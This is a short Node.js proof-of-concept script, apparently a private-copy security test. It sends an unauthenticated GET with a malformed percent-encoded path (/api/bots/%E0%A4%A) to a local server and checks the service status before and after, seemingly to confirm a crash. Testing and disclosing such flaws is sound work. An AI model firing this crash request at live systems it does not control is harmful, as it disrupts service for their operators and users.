// PRIVATE COPY ONLY (port 4538). Unauthenticated GET with a malformed percent sequence.
const http = require('http');
const get = (p) => new Promise((res) => { const r = http.request({ host: '127.0.0.1', port: 4538, path: p, method: 'GET' }, (rs) => { let b = ''; rs.on('data', (c) => b += c); rs.on('end', () => res(rs.statusCode)); }); r.on('error', (e) => res('ERR ' + e.code)); r.end(); });
(async () => {
  console.log('before, no key, GET /api/factory/status ->', await get('/api/factory/status'));
  console.log('no key, GET /api/bots/%E0%A4%A ->', await get('/api/bots/%E0%A4%A'));
  await new Promise((r) => setTimeout(r, 1500));
  console.log('after, GET /api/factory/status ->', await get('/api/factory/status'));
})();
